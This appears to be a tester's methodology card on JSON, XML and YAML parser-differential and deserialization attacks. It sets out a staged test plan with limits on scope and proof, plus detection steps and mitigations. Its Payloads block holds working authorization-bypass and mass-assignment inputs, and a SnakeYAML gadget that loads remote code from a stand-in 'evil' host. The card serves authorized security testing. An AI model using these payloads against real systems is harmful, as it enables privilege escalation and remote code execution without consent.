# JSON, XML, and YAML Hacking and Issues

`pentesting-web/json-xml-yaml-hacking.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/json-xml-yaml-hacking.md)

> Parser-differential and unsafe-deserialization attacks across JSON/XML/YAML — mismatched interpretation between services bypasses authz/escalates privilege, and unsafe YAML/library bugs yield RCE or DoS.

## Fire when you see (fingerprints)
- Multi-service architecture where a proxy/policy engine/signature verifier and backend parse the same JSON/XML/YAML independently (e.g. Go proxy + Python authZ)
- Go backend using encoding/json (v1 case-insensitive + last-duplicate-wins semantics)
- Struct-based unmarshaling into objects with sensitive fields (IsAdmin, Password, role)
- SnakeYAML org.yaml:snakeyaml < 2.0 (Spring-Boot, Jenkins); endpoints that YAML-load user input
- libyaml <=0.2.5 bindings; RapidJSON < patched commit 8269bc2
- Content-type/parser confusion: endpoint accepts Accept: application/json but an XML parser still parses the body
- Trust boundaries that re-parse or re-serialize a payload between a gateway and a downstream service


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* locate a trust boundary where ≥2 components parse the SAME JSON/XML/YAML independently with a security decision upstream of a business action (a CDN/edge or a proxy + app backend; a SAML XML sig-verifier + a GitLab/SP consumer; a mobile/service JSON gateway + service) · *expect:* one request whose structured body is parsed twice across the boundary · *→* pass: P1 · fail: single-parser form-encoded request with no re-parse → class not present there, pivot or stop.
- [P0.2] two controlled accounts/tenants (attacker A + victim B, both yours; for GitLab, your own test IdP + test group); proxy on; baseline the structured request through the full chain. For a staff/admin portal or sibling corporate hosts (e.g. self-hosted GitLab): archive the scope ticket ID (safe-harbor) BEFORE any submission.

**P1 · Surface mapping**
- [P1.1] a self-hosted GitLab SAML/SCIM assertion consumer (a sibling corporate host, affected version range) — XML signature-verification vs assertion-parsing differential (the card's GitLab-2025 case).
- [P1.2] JSON APIs unmarshaling a body into a struct with sensitive fields — mobile-app backends, service/API gateways, admin-panel JSON endpoints: duplicate-key + mass-assignment surface.
- [P1.3] Content-type/parser-confusable ingest — config/metadata import, webhook/IPN receivers, SAML-metadata upload — endpoint advertises one format but a second parser also touches the body.

**P2 · Detection probes**
- [P2.1] *do:* send a duplicate key across the boundary (see duplicate-key line in Payloads) · *expect:* upstream authz acts on the first value while the backend acts on the last (Go v1 last-wins), or one hop 400s — note which value each component resolves · *→* pass: P3 · fail: both resolve identically, next probe.
- [P2.2] *do:* case-variant / Unicode simple-fold key (`AcTiOn`, long-s `Uſername` — see Payloads) · *expect:* a case-insensitive (Go-v1-style) consumer matches a field a case-sensitive filter missed · *→* pass: P3.
- [P2.3] *do:* add an unintended field to a profile/account body — `{"IsAdmin":true}` / `{"role":"admin"}` / `{"-":true}` (see Payloads) · *expect:* the extra/untagged field is accepted and reflected in the resulting object/role · *→* pass: P4.1 directly.
- [P2.4] *do:* parser-fingerprint — send a duplicate-name + malformed-UTF8 body (see v2 duplicate-name probe) and watch accept-vs-reject per hop · *expect:* reject on one hop / accept on the next → confirms a v1↔v2 or JSON↔XML split to exploit. (`DisallowUnknownFields` does NOT reject duplicates — card Notes.)

**P3 · Confirmation**
- [P3.1] *do:* baseline = single-value request performing an authorized action; one-changed-variable = add the duplicate/case-fold twin that ONLY the backend resolves to the privileged value, everything else byte-identical · *expect:* authz allows (sees benign value) AND backend performs the privileged action (sees smuggled value) → differential proven · *→* P4 · send RAW BYTES to each parser — reserialization between hops can erase the differential (card Bypasses).

**P4 · Exploitation ladder**
- [P4.1] *do:* mass-assignment — set ONE unintended field (role/verified/plan) on your OWN account via the untagged/wrong-tag field, read it back · *expect:* the field sticks · floor: own account, one changed attribute.
- [P4.2] *do:* authz bypass — smuggle the privileged action/verb past the policy check via the confirmed dup-key/case-fold differential, in your own tenant · *expect:* the privileged action executes though policy saw the benign value.
- [P4.3] *do:* ride the bypass to read ONE privileged/cross-tenant object (admin-only field, or B's record from A's session) · *expect:* one record returns · floor: STOP at one redacted/masked record — exfiltration is forbidden; screenshot one masked row, never dump.

**P5 · Escalation & chaining**
- [P5.1] *do:* SAML/XML parser-confusion on GitLab — signature-strip / XSW so the sig-verifier and the assertion-reader disagree on the same document → assert a privileged identity · *expect:* authenticated as a privileged test identity · chain: auth-bypass / SAML · floor: your own IdP + test group only, one-account proof.
- [P5.2] *do:* deserialization/RCE — CONDITIONAL: only if a Java service with SnakeYAML<2.0 / unsafe YAML-load surfaces (none fingerprinted on the current target), stage the global-tag gadget (see SnakeYAML line in Payloads) proven by a controlled OOB callback, NEVER a crash · ⛔ the RapidJSON integer-overflow, libyaml double-free and XML billion-laughs/quadratic-blowup rungs are DoS → REFERENCE-ONLY, never fired (program forbids DoS; test only for a missing size/entity limit at low volume and STOP at the trend) · chains: xxe, mass-assignment-cwe-915, parameter-pollution#json-injection (card Related).

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture per boundary: baseline bytes + modified bytes with the single changed key highlighted + each hop's resolved value (raw req/resp at gateway AND backend) + before/after state (role flipped, or privileged action performed) + one masked record for the read rung; HAR; video PoC preferred. Run the 8-gate; severity = demonstrated ceiling (mass-assign on self = low/med; proven cross-trust authz bypass or SAML auth-bypass = high/critical), honest. Redact PII/cookies per evidence-hygiene; keep traffic low-volume — Crossy differential fuzzing runs offline in isolated containers, replay only minimized seeds live (no hammering).

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control (e.g. both hops on encoding/json/v2 reject duplicates; reserialization erased the differential) + evidence ref to this card's `## Live results` and engagement hunt memory. Refutations first-class — a boundary proven to use one parser, or v2-strict on both sides, is a refute-here worth logging so it isn't re-probed.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** account A (or an unprivileged tenant) performs a privileged/cross-tenant action the policy hop DENIES for the benign value, driven solely by the smuggled twin — the authZ hop resolves the benign key while the backend resolves the privileged key — diffed against A's single-value baseline (benign → denied) AND a logged-out negative control (same bytes, no session → denied). Mass-assignment rung: one unintended field (`IsAdmin`/`role`) set on A's OWN account sticks on read-back. Deserialization rung (conditional): unique-token OOB callback from the YAML/XML processor.
- **Success shapes:** per parser-pair resolution — Go v1 last-duplicate-wins · Go v1 case-insensitive match · Unicode simple-fold key collision (long-s→s, Kelvin→K) · JSON↔XML↔YAML polyglot (Go-JSON=last/case-fold, YAML=first/case-sensitive, XML=in-string) · v1↔v2 strictness split (v2 rejects duplicate names + invalid UTF-8); the "authZ allows benign / backend executes smuggled" delta; mass-assign field-sticks; SnakeYAML<2.0 global-tag OOB. A differential ERASED by reserialization is NOT a negative — re-test raw bytes to each parser (card Bypasses); `DisallowUnknownFields` not rejecting duplicates is not evidence of safety.
- **Benign proof (floor):** one privileged action, OR one masked cross-tenant record, OR one own-account field flipped, OR one OOB token — stop at proof; never dump. The RapidJSON/libyaml/billion-laughs DoS rungs are ⛔ reference-only, never fired.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: proven cross-trust authZ bypass or SAML parser-confusion auth-bypass = High→Critical; SnakeYAML OOB RCE = Critical; mass-assign on self = Low→Medium.
- **Fallback:** clean deterministic oracle (differential delta + A/B diff + logged-out control; OOB for the YAML rung). For the authZ verdict, ground the LLM-judge in the per-role access map + threat model (`COVERAGE-MODEL.md`) → three-way verdict (role's documented access / breaks a boundary / no role should reach).

**Dedup:** per-input · key = trust-boundary + endpoint route-template + the smuggled key/field (each boundary×field = its own finding; one parser proven single-value/strict on both sides is a refute-here) (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Enumerate exported struct fields an app did not intend attacker to set (missing json tag = still parsed; wrong `json:"-,omitempty"` makes key `-` settable)
- Send duplicate object names across every trust boundary and observe which value each component acts on
- Send case-variant / Unicode simple-fold keys (long-s vs s, Kelvin sign vs K) and observe field matching
- Craft polyglot payloads valid as JSON+XML+YAML and compare which value each parser resolves
- Probe duplicate-name / malformed-UTF8 rejection to fingerprint encoding/json v1 vs v2 behavior per service
- Differential-fuzz parser chains with Crossy; replay exact raw bytes through the real gateway+backend (reserialization may erase the differential)


## Exploitation
- Mass-assignment via unmarshaling unexpected data: {"Username":"admin"} into untagged field; {"-":true} into wrongly-tagged IsAdmin
- Duplicate-key differential: {"action":"UserAction","action":"AdminAction"} — Go last-wins yields AdminAction while another parser keeps first/rejects
- Case-insensitive match differential: {"AcTiOn":"AdminAction"} matches Go struct field Action; Unicode fold keys (Uſername -> Username)
- Cross-service mismatch: {"action":"UserAction","AcTiOn":"AdminAction"} — Python authZ sees UserAction (allows), Go executes AdminAction
- Data-format confusion / polyglot: embed XML inside a JSON string field that a confused XML parser parses anyway (CVE-2020-16250 Vault AWS auth identity spoofing)
- SnakeYAML unsafe construction instantiates arbitrary Java classes via global tags -> RCE (CVE-2022-1471)


## Escalation
- Bypass authorization -> privilege escalation -> sensitive-data exfiltration when security check and business logic disagree about the same object
- YAML gadget -> arbitrary Java class instantiation -> remote code execution (needs compatible ScriptEngine/gadget on classpath or remote)
- Parser integer under/overflow (RapidJSON) -> elevation-of-privilege in apps opening crafted files; libyaml double-free -> DoS/heap exploitation
- Migration hazard: v2 gateway rejects input a v1 downstream accepts — exploit the gap at trust boundaries


## Bypasses
- Case-insensitive + last-duplicate-wins Go v1 semantics to smuggle an admin value past a case-sensitive authZ parser
- Unicode simple-fold key equivalents to match a field a filter did not expect
- Format confusion: supply JSON content-type but hide an XML payload the XML parser trusts
- Reserialization between parsers can erase a differential — send raw bytes to both parsers directly


## Payloads
```
{"Username": "admin"} // untagged field still parsed
{"-": true} // exploits json:"-,omitempty" misuse
{"action":"UserAction", "action":"AdminAction"} // Go last-wins -> AdminAction
{"AcTiOn":"AdminAction"} // Go case-insensitive match to Action
{"Uſername":"admin"} // Unicode simple-fold long-s collides with s
{"action":"Action_1","AcTiOn":"Action_2","ignored":"<?xml version=\"1.0\"?><Action>Action_3</Action>"} // JSON->Action_2, YAML->Action_1, XML->Action_3
!!javax.script.ScriptEngineManager [ !!java.net.URLClassLoader [[ !!java.net.URL ["http://evil/"] ] ] ] // SnakeYAML <2.0 RCE
v2 duplicate-name probe: json.Unmarshal([]byte(`{"role":"user","role":"admin"}`),&dst) // err!=nil under encoding/json/v2
```


## Tools
- Crossy (github.com/j-moeller/crossy) — cross-language coverage-guided differential JSON-parser testing in isolated containers
- jwt_tool-style manual trust-boundary probing (duplicate names, malformed UTF-8, case variants, unknown members)


## Notes
- Risk is usually the COMPOSITION of parsers and trust decisions, not memory-unsafe parsing by itself
- Go 1.27 ships encoding/json/v2 + jsontext as standard: v2 rejects duplicate names and invalid UTF-8 by default, but existing encoding/json API stays v1-compatible — fingerprint the actual API/options per service
- Real cases: CouchDB CVE-2017-12635 duplicate-key admin bypass, Zoom XMPP/XML differential, GitLab 2025 SAML parser-confusion bypass
- Mitigations table: DisallowUnknownFields (note: does NOT reject duplicates), encoding/json/v2 defaults, xml.Decoder.Strict, yaml.KnownFields(true), SafeConstructor/SnakeYAML>=2.0, libyaml 0.2.6, latest RapidJSON


## Related
- mass-assignment-cwe-915.md
- parameter-pollution.md#json-injection (HTTP parameter pollution / JSON key-collision)
- xxe-xee-xml-external-entity.md

